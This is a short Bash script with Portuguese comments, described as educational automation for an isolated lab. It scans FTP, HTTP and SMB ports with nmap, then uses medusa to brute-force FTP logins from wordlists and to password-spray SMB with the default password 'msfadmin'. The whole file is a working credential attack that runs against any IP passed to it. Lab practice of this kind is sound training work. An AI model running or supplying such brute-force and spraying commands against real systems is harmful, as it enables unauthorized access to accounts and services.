Bash
#!/usr/bin/env bash
# Script educativo para automação de testes controlados em laboratório isolado
# Uso: ./audit_lab.sh <IP_ALVO>

TARGET="$1"

if [ -z "$TARGET" ]; then
  echo "Uso: $0 <IP_DO_ALVO>"
  exit 1
fi

echo "[*] Iniciando reconhecimento de portas (FTP, HTTP, SMB) em $TARGET..."
nmap -sV -p 21,80,139,445 "$TARGET"

echo "[*] Executando teste controlado de força bruta em FTP..."
medusa -h "$TARGET" -U ../wordlists/users.txt -P ../wordlists/passwords.txt -M ftp -t 4

echo "[*] Executando teste controlado de password spraying em SMB..."
medusa -h "$TARGET" -U ../wordlists/users.txt -p "msfadmin" -M smbnt -t 2

echo "[*] Testes concluídos. Revise os resultados e os logs do ambiente alvo."
